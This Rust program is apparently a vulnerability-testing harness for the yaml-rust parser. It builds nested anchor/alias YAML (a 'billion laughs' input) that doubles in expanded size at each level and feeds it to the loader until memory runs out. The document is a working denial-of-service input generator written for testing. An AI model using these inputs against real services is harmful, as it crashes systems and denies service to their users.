// PoV: yaml-rust / alias — anchor/alias doubling (billion laughs) — no node budget
// Amplifier: anchor/alias doubling (billion laughs) — no node budget
// Expected terminal signal: out-of-memory.
//
//   cargo run --release --bin pov-01-alias        # escalate

fn generate(n: u64) -> Vec<u8> {
    let mut s = String::from("a0: &a0 [\"x\",\"x\"]\n");
    for i in 1..n {
        s.push_str(&format!("a{i}: &a{i} [*a{}, *a{}]\n", i - 1, i - 1));
    }
    s.push_str(&format!("root: *a{}\n", n.saturating_sub(1)));
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let text = std::str::from_utf8(data).map_err(|e| e.to_string())?;
    match yaml_rust::YamlLoader::load_from_str(text) {
        Ok(_docs) => Ok(()),
        Err(e) => Err(e.to_string()),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
